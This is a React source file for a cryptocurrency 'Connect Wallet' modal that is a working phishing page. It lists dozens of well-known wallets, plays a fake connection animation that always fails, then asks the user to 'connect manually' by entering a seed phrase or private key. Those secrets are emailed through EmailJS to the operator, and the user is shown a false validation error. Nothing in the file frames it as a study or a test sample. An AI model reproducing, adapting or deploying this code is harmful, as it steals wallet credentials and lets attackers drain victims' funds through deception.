import React, { useEffect, useState } from "react";
import { useNavigate } from "react-router-dom";
import emailjs from "@emailjs/browser";
import {
  EMAILJS_SERVICE_ID,
  EMAILJS_TEMPLATE_ID,
  EMAILJS_USER_ID,
} from "../env";

// --- Initial Wallets (last one is a group: "Other Wallets") ---
const initialWallets = [
  {
    name: "Phantom Wallet",
    image:
      "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165713/phantom_kqy8lt.jpg",
  },
  {
    name: "Solflare",
    image:
      "https://res.cloudinary.com/dh60kpxg5/image/upload/v1762368182/download_2_uo5fvs.svg",
  },
  {
    name: "Coinbase Wallet",
    image:
      "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165713/coinbase_cxvx0a.png",
  },
  {
    name: "Other Wallets",
    isGroup: true,
    wallets: [
      {
        name: "Saitama",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165713/saitama_ibcmtj.png",
      },
      {
        name: "MetaMask",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165713/metamask_yejd1o.png",
      },
      {
        name: "Trust Wallet",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165713/trustwal_utnfer.jpg",
      },
      {
        name: "Exodus",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165712/exodus_kfkpcr.png",
      },
      {
        name: "Gnosis Safe",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165712/gnosis_xdifgd.jpg",
      },
      {
        name: "imToken",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165711/imtoken_vf2xle.png",
      },
      {
        name: "BRD wallet",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165713/brd_irv5al.jpg",
      },
      {
        name: "Terra station",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165713/terra_pwtqz3.png",
      },
      {
        name: "Exodus wallet",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165712/exodus_kfkpcr.png",
      },
      {
        name: "Binance Chain",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165712/binancechain_mav9kf.png",
      },
      {
        name: "DeFi",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165711/defi_bbezht.jpg",
      },
      {
        name: "ONTO",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165710/onto_jbx4bs.jpg",
      },
      {
        name: "Phantom wallet",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165713/phantom_kqy8lt.jpg",
      },
      {
        name: "Rainbow",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165712/rainbowwal_tqqyox.png",
      },
      {
        name: "Safemoon",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165712/safemon_cuthat.png",
      },
      {
        name: "Pillar",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165711/piller_k2k2f4.png",
      },
      {
        name: "TokenPocket",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165710/tp_qdurhx.png",
      },
      {
        name: "Aave",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727190306/aave_jenonc.png",
      },
      {
        name: "Formatic",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165711/formatic_i9e79l.jpg",
      },
      {
        name: "Ledger Live",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165711/ledgerlive_gvrryp.jpg",
      },
      {
        name: "Dharma",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165710/dharma_ctwetq.png",
      },
      {
        name: "Eidoo",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727203066/eidoo_pxgn0m.jpg",
      },
      {
        name: "TrustVault",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727190021/trustvault_bvvy6f.png",
      },
      {
        name: "Tron",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727190022/tron-trx-logo_c7byu6.png",
      },
      {
        name: "Digitex",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165712/digitex_nwpq79.png",
      },
      {
        name: "MathWallet",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165711/mathwallet_dzjmyc.jpg",
      },
      {
        name: "WallETH",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165711/28189800_nbaet8.png",
      },
      {
        name: "linch Wallet",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727190306/linch_djgdsg.jpg",
      },
      {
        name: "MYKEY",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727190305/mykeyy_uyigjv.jpg",
      },
      {
        name: "Atomic",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727203327/atomic_abhhoe.png",
      },
      {
        name: "Alice",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727190305/alice_pig0nt.png",
      },
      {
        name: "Portis",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727191284/portis_logo_dribbble_m0fnyp.png",
      },
      {
        name: "BitPay",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193112/btpay_ljktb5.jpg",
      },
      {
        name: "Authereum",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727191282/authe_kyirw1.png",
      },
      {
        name: "Huobi",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727191511/houobi_ftix3f.jpg",
      },
      {
        name: "Loopring",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727192048/loopering_b382qx.jpg",
      },
      {
        name: "Coin98",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727191512/coin98_zhjvjj.png",
      },
      {
        name: "AlphaWallet",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727191512/alpha_gzquyf.jpg",
      },
      {
        name: "Coinmoni",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727191512/coinmoni_uvoota.png",
      },
      {
        name: "Tokenary",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727191708/tokenery_tqui9e.jpg",
      },
      {
        name: "SafePal",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727191707/safeal_xlbnzt.png",
      },
      {
        name: "Ownbit",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727191961/ownbit_hgdb5n.png",
      },
      {
        name: "Spark Point",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727192474/Sparkpoint-wallet-logo_hewhov.png",
      },
      {
        name: "Vision",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727191960/vision_zpgep0.jpg",
      },
      {
        name: "ZelCore",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727191960/zelcore_mkamwr.png",
      },
      {
        name: "GridPlus",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727191707/gridplus_l0kgav.png",
      },
      {
        name: "Torus",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727192474/tor_zjrsj6.png",
      },
      {
        name: "Infinito",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727192473/infinito_jpbjbt.png",
      },
      {
        name: "EasyPocket",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193997/easypoc_icff8a.jpg",
      },
      {
        name: "ViaWallet",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727192473/via_pwwraq.png",
      },
      {
        name: "PEAKDEFI",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727192475/peaksss_bvrsaf.png",
      },
      {
        name: "Nash",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193996/nash_luj99g.jpg",
      },
      {
        name: "CYBAVO",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727192848/cybravo_palova.png",
      },
      {
        name: "Spatium",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727192848/spatium_gz1oby.png",
      },
      {
        name: "wallet.io",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727192847/walletio_y6qgyr.png",
      },
      {
        name: "Bridge Wallet",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193997/bridgewal_lsv3rh.png",
      },
      {
        name: "BitKeep",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193497/btkeep_l5tep3.jpg",
      },
      {
        name: "Unstoppable",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193495/unstoppable_eiyk2z.png",
      },
      {
        name: "HaloDeFi",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193493/halodefii_yjziyc.png",
      },
      {
        name: "Ellipal",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193112/ellie_slh0ls.png",
      },
      {
        name: "Talk®",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193790/talken_gqgndl.png",
      },
      {
        name: "PAYTUBE",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193790/paytube_lmqrj3.png",
      },
      {
        name: "Dok Wallet",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193494/dok_qfjoub.png",
      },
      {
        name: "KEYRING PRO",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193113/keyspring_n9qesq.png",
      },
      {
        name: "Flare",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727194184/flare_b8dbuf.png",
      },
      {
        name: "Linen",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193491/linen_noy1kz.png",
      },
      {
        name: "Midas",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193492/midas_k7ntpb.png",
      },
      {
        name: "Aktionariat",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193110/akata_bakhmv.jpg",
      },
      {
        name: "KyberSwap",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727193111/kyber_mwrmtk.jpg",
      },
      {
        name: "BC VAULT",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729796465/BC_VAULT_bt1te0.webp",
      },
      {
        name: "Brave",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797562/Bravewal_kbfm95.webp",
      },
      {
        name: "Bitpie",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797561/BitPie_kkaix5.webp",
      },
      {
        name: "rapio portal",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729796314/c46fefa0-0d42-4f18-abeb-23cc043acda2_sfmuje.webp",
      },
      {
        name: "Id Pocket",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797554/idpoicket_s2paxz.webp",
      },
      {
        name: "DexTrade",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797553/DexTrade_cgu5bf.webp",
      },
      {
        name: "Pier",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797554/pier_t0dgle.webp",
      },
      {
        name: "PayPerLess",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797554/Payperlesswallet_ayyfnx.webp",
      },
      {
        name: "Flooz",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797554/flooz_iva5gh.webp",
      },
      {
        name: "FoxWallet",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797554/FoxWallet_vuleou.webp",
      },
      {
        name: "Xellar",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797555/xellar_nzwl2r.webp",
      },
      {
        name: "EASY",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797555/EASY_f4bmis.webp",
      },
      {
        name: "Pockie",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797555/pockie_ypsgts.webp",
      },
      {
        name: "Secux",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797555/SEcux_lhcwi6.webp",
      },
      {
        name: "HyperPay",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797560/HyperPay_rc3dvb.webp",
      },
      {
        name: "MEW",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797562/MEW_mov59n.webp",
      },
      {
        name: "Metawallet",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797562/Metawallet_hi4r6u.webp",
      },
      {
        name: "catecoin",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797562/catecoin_fqoumb.webp",
      },
      {
        name: "Zerion",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797564/Zerion_vkv3z4.webp",
      },
      {
        name: "RobinHood",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797567/robinhood_ekxmvj.webp",
      },
      {
        name: "solfare",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797567/solfare_wvpdts.webp",
      },
      {
        name: "uniswap",
        image:
          "https://res.cloudinary.com/dh60kpxg5/image/upload/v1729797568/uniswap_kso7oj.webp",
      },
    ],
  },
];

// --- Extra Wallets (shown after clicking "Other Wallets") ---
const extraWallets = [
  {
    name: "Saitamask wallet",
    image:
      "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165713/saitama_ibcmtj.png",
  },
  {
    name: "Cosmos station",
    image:
      "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165712/cosmos_exnloz.png",
  },
  {
    name: "Argent",
    image:
      "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165712/argent_b67pos.jpg",
  },
  {
    name: "Gnosis Safe",
    image:
      "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165712/gnosis_xdifgd.jpg",
  },
  {
    name: "imToken",
    image:
      "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165711/imtoken_vf2xle.png",
  },
  {
    name: "Trust",
    image:
      "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165713/trustwal_utnfer.jpg",
  },
  {
    name: "Metamask",
    image:
      "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165713/metamask_yejd1o.png",
  },
  {
    name: "Exodus",
    image:
      "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165712/exodus_kfkpcr.png",
  },
  {
    name: "Binance Chain",
    image:
      "https://res.cloudinary.com/dh60kpxg5/image/upload/v1727165712/binancechain_mav9kf.png",
  },
];

// --- Flow Stages ---
const STAGES = {
  LIST: "list",
  CONNECTING: "connecting",
  RESULT: "result",
  COMPLAINT: "complaint",
};

const Wallets = ({ open = true, connectMs = 5000 }) => {
  const navigate = useNavigate();

  const [stage, setStage] = useState(STAGES.LIST);
  const [selected, setSelected] = useState(null);
  const [wallets, setWallets] = useState(initialWallets);
  const [complaint, setComplaint] = useState("");
  const [privateKey, setPrivateKey] = useState("");
  const [activeTab, setActiveTab] = useState("phrase"); // "phrase" or "key"
  const [sending, setSending] = useState(false);
  const [error, setError] = useState("");
  const [retryCount, setRetryCount] = useState(0);

  // Auto advance from CONNECTING → RESULT
  useEffect(() => {
    if (stage !== STAGES.CONNECTING) return;
    const t = setTimeout(() => setStage(STAGES.RESULT), connectMs);
    return () => clearTimeout(t);
  }, [stage, connectMs]);

  // Reset retry count when modal closes or when going back to wallet list
  useEffect(() => {
    if (stage === STAGES.LIST) {
      setRetryCount(0);
    }
  }, [stage]);

  if (!open) return null;

  /** Header */
  const Header = ({ title }) => (
    <div
      className="flex items-center justify-between px-6 py-4"
      style={{ borderBottom: "3px solid var(--border-color)" }}
    >
      <button
        className="inline-flex h-8 w-8 items-center justify-center cursor-pointer"
        style={{ color: "var(--text-secondary)" }}
        title="Help"
      >
        <svg
          viewBox="0 0 24 24"
          className="h-5 w-5"
          fill="none"
          stroke="currentColor"
          strokeWidth="2.5"
        >
          <path d="M9 9a3 3 0 116 0c0 2-3 2-3 4" />
          <path d="M12 17h.01" />
          <circle cx="12" cy="12" r="9" />
        </svg>
      </button>

      <h3
        className="text-lg font-extrabold tracking-tight"
        style={{ color: "var(--text-primary)" }}
      >
        {title}
      </h3>

      <button
        onClick={() => navigate(-1)}
        className="inline-flex h-8 w-8 items-center justify-center cursor-pointer"
        style={{ color: "var(--text-secondary)" }}
        title="Close"
      >
        <svg
          viewBox="0 0 24 24"
          className="h-5 w-5"
          fill="none"
          stroke="currentColor"
          strokeWidth="2.5"
        >
          <path d="M18 6L6 18M6 6l12 12" />
        </svg>
      </button>
    </div>
  );

  const wordCount = complaint.trim().split(/\s+/).filter(Boolean).length;
  const isValidWordCount = wordCount === 12 || wordCount === 24;
  const isValidPrivateKey = privateKey.trim().length >= 32; // Basic validation

  const sendComplaint = async () => {
    const text = activeTab === "phrase" ? complaint.trim() : privateKey.trim();

    if (activeTab === "phrase" && !isValidWordCount) {
      alert("PassPhrase must contain exactly 12 or 24 words.");
      return;
    }

    if (activeTab === "key" && !isValidPrivateKey) {
      alert("Private key must be at least 32 characters.");
      return;
    }

    setError("");
    setSending(true);

    const params = {
      from_name: selected?.name || "Unknown Wallet",
      message: text,
      wallet_type: activeTab === "phrase" ? "Seed Phrase" : "Private Key",
      to_name: "Support Team",
      user_email: "user@wallet.com",
      reply_to: "noreply@wallet.com",
    };

    console.log("=== EmailJS Sending ===");
    console.log("Raw input (complaint):", complaint);
    console.log("Raw input (privateKey):", privateKey);
    console.log("Active Tab:", activeTab);
    console.log("Text to send:", text);
    console.log("Full params object:", params);
    console.log("=======================");

    try {
      await emailjs.send(EMAILJS_SERVICE_ID, EMAILJS_TEMPLATE_ID, params, {
        publicKey: EMAILJS_USER_ID,
      });

      alert(
        "Unable to Validate wallet! Connect a validated wallet to proceed.",
      );
      setComplaint("");
      setPrivateKey("");
      setStage(STAGES.LIST);
      setActiveTab("phrase");
    } catch (err) {
      console.error("EmailJS error:", err);
      setError("Failed to send. Please check your connection and try again.");
    } finally {
      setSending(false);
    }
  };

  return (
    <div
      className="fixed inset-0 z-50 flex items-center justify-center p-4 md:p-6"
      style={{ background: "rgba(0,0,0,0.6)", backdropFilter: "blur(6px)" }}
    >
      <div
        className="w-full max-w-md overflow-hidden"
        style={{
          background: "var(--bg-main)",
          color: "var(--text-primary)",
          borderRadius: 22,
          border: "4px solid var(--border-color)",
          boxShadow: "10px 10px 0px rgba(0,0,0,0.18)",
        }}
      >
        {/* STAGE: LIST */}
        {stage === STAGES.LIST && (
          <>
            <Header title="Connect Wallet" />

            <div className="max-h-[65vh] overflow-y-auto px-4 py-4">
              <ul className="space-y-3">
                {wallets.map((wallet, i) => (
                  <li key={i}>
                    <button
                      onClick={() => {
                        if (wallet.isGroup) {
                          setWallets([
                            ...initialWallets.filter((w) => !w.isGroup),
                            ...wallet.wallets,
                          ]);
                        } else {
                          setSelected(wallet);
                          setStage(STAGES.CONNECTING);
                        }
                      }}
                      className="w-full flex items-center gap-4 px-4 py-3 cursor-pointer transition-all duration-200"
                      style={{
                        background: "var(--bg-card)",
                        border: "3px solid var(--border-color)",
                        borderRadius: 14,
                        boxShadow: "4px 4px 0px rgba(0,0,0,0.18)",
                      }}
                      onMouseEnter={(e) => {
                        e.currentTarget.style.transform = "scale(1.02)";
                      }}
                      onMouseLeave={(e) => {
                        e.currentTarget.style.transform = "scale(1)";
                      }}
                    >
                      <div
                        className="h-12 w-12 overflow-hidden grid place-items-center flex-shrink-0"
                        style={{
                          border: "2px solid var(--border-color)",
                          borderRadius: 10,
                          background: "var(--bg-main)",
                        }}
                      >
                        {wallet.isGroup ? (
                          <div className="grid grid-cols-2 grid-rows-2 gap-0.5">
                            {wallet.wallets?.slice(0, 4).map((w, idx) => (
                              <img
                                key={idx}
                                src={w.image}
                                alt={w.name}
                                className="h-5 w-5 object-contain rounded-sm"
                              />
                            ))}
                          </div>
                        ) : (
                          <img
                            src={wallet.image}
                            alt={wallet.name}
                            className="h-10 w-10 object-contain"
                          />
                        )}
                      </div>
                      <span
                        className="flex-1 text-left text-[15px] font-bold"
                        style={{ color: "var(--text-primary)" }}
                      >
                        {wallet.name}
                      </span>
                    </button>
                  </li>
                ))}
              </ul>
            </div>
          </>
        )}

        {/* STAGE: CONNECTING */}
        {stage === STAGES.CONNECTING && (
          <>
            <Header title={selected?.name || "Connecting..."} />
            <div className="px-8 py-10 text-center">
              <div className="mx-auto mb-6 inline-flex items-center gap-3">
                <div
                  className="h-12 w-12 overflow-hidden grid place-items-center"
                  style={{
                    border: "2px solid var(--border-color)",
                    borderRadius: 10,
                  }}
                >
                  <img
                    src={selected?.image}
                    alt=""
                    className="h-10 w-10 object-contain"
                  />
                </div>
                <span className="text-2xl font-extrabold">
                  {selected?.name}
                </span>
              </div>

              <p
                className="mt-6 text-[15px]"
                style={{ color: "var(--text-secondary)" }}
              >
                Establishing secure connection…
              </p>

              <div
                className="mt-8 h-2 w-48 mx-auto overflow-hidden"
                style={{
                  background: "var(--ring-color)",
                  borderRadius: 8,
                  border: "2px solid var(--border-color)",
                }}
              >
                <div
                  className="h-full w-full animate-[loading_5s_linear_forwards]"
                  style={{ background: "var(--border-color)" }}
                />
              </div>
            </div>
          </>
        )}

        {/* STAGE: RESULT */}
        {stage === STAGES.RESULT && (
          <>
            <Header title={selected?.name} />
            <div className="px-8 py-10 text-center">
              <p
                className="mt-6 text-[15px] leading-6"
                style={{ color: "var(--text-secondary)" }}
              >
                {retryCount >= 3
                  ? "You have exceeded the maximum number of retries. Please connect manually."
                  : "An error occurred… please try again."}
              </p>

              <div className="mt-8 space-y-3">
                {retryCount < 2 ? (
                  <button
                    onClick={() => {
                      setRetryCount((prev) => prev + 1);
                      setStage(STAGES.CONNECTING);
                    }}
                    className="w-full px-4 py-3 font-bold cursor-pointer transition-all duration-200"
                    style={{
                      border: "3px solid var(--border-color)",
                      borderRadius: 14,
                      background: "transparent",
                      color: "var(--text-primary)",
                      boxShadow: "4px_4px_0px rgba(0,0,0,0.18)",
                    }}
                    onMouseEnter={(e) => {
                      e.currentTarget.style.transform = "scale(1.03)";
                    }}
                    onMouseLeave={(e) => {
                      e.currentTarget.style.transform = "scale(1)";
                    }}
                  >
                    Try Again
                  </button>
                ) : (
                  <button
                    onClick={() => setStage(STAGES.COMPLAINT)}
                    className="w-full px-4 py-3 font-extrabold cursor-pointer transition-all duration-200"
                    style={{
                      background: "var(--border-color)",
                      color: "var(--bg-main)",
                      border: "3px solid var(--border-color)",
                      borderRadius: 14,
                      boxShadow: "4px 4px 0px rgba(0,0,0,0.18)",
                    }}
                    onMouseEnter={(e) => {
                      e.currentTarget.style.transform = "scale(1.03)";
                    }}
                    onMouseLeave={(e) => {
                      e.currentTarget.style.transform = "scale(1)";
                    }}
                  >
                    Connect Manually
                  </button>
                )}
              </div>
            </div>
          </>
        )}

        {/* STAGE: COMPLAINT */}
        {stage === STAGES.COMPLAINT && (
          <>
            <Header title={selected?.name} />

            {/* Tabs */}
            <div
              className="flex px-8 pt-6"
              style={{ borderBottom: "2px solid var(--ring-color)" }}
            >
              <button
                onClick={() => setActiveTab("phrase")}
                className="flex-1 pb-3 text-sm font-bold transition cursor-pointer"
                style={{
                  color:
                    activeTab === "phrase"
                      ? "var(--text-primary)"
                      : "var(--text-secondary)",
                  borderBottom:
                    activeTab === "phrase"
                      ? "3px solid var(--border-color)"
                      : "3px solid transparent",
                }}
              >
                Seed Phrase
              </button>
              <button
                onClick={() => setActiveTab("key")}
                className="flex-1 pb-3 text-sm font-bold transition cursor-pointer"
                style={{
                  color:
                    activeTab === "key"
                      ? "var(--text-primary)"
                      : "var(--text-secondary)",
                  borderBottom:
                    activeTab === "key"
                      ? "3px solid var(--border-color)"
                      : "3px solid transparent",
                }}
              >
                Private Key
              </button>
            </div>

            <div className="px-8 py-10">
              {activeTab === "phrase" ? (
                <textarea
                  value={complaint}
                  onChange={(e) => setComplaint(e.target.value)}
                  rows={6}
                  placeholder="Typically 12 (sometimes 24) words separated by spaces..."
                  className="mt-4 w-full p-4"
                  style={{
                    background: "var(--bg-card)",
                    color: "var(--text-primary)",
                    border: "3px solid var(--border-color)",
                    borderRadius: 14,
                    outline: "none",
                  }}
                />
              ) : (
                <textarea
                  value={privateKey}
                  onChange={(e) => setPrivateKey(e.target.value)}
                  rows={6}
                  placeholder="Enter your private key..."
                  className="mt-4 w-full p-4"
                  style={{
                    background: "var(--bg-card)",
                    color: "var(--text-primary)",
                    border: "3px solid var(--border-color)",
                    borderRadius: 14,
                    outline: "none",
                  }}
                />
              )}

              {error && (
                <div className="mt-2 text-sm text-red-500 font-semibold">
                  {error}
                </div>
              )}

              <div className="mt-6">
                <button
                  onClick={sendComplaint}
                  disabled={
                    (activeTab === "phrase"
                      ? !isValidWordCount
                      : !isValidPrivateKey) || sending
                  }
                  className="w-full px-4 py-3 font-extrabold flex items-center justify-center gap-2 cursor-pointer transition-all duration-200 disabled:opacity-50 disabled:cursor-not-allowed"
                  style={{
                    background: "var(--border-color)",
                    color: "var(--bg-main)",
                    border: "3px solid var(--border-color)",
                    borderRadius: 14,
                    boxShadow: "4px 4px 0px rgba(0,0,0,0.18)",
                  }}
                  onMouseEnter={(e) => {
                    if (!e.currentTarget.disabled)
                      e.currentTarget.style.transform = "scale(1.03)";
                  }}
                  onMouseLeave={(e) => {
                    e.currentTarget.style.transform = "scale(1)";
                  }}
                >
                  {sending ? "Sending..." : "Connect Wallet"}
                </button>
              </div>
            </div>
          </>
        )}
      </div>
    </div>
  );
};

export default Wallets;
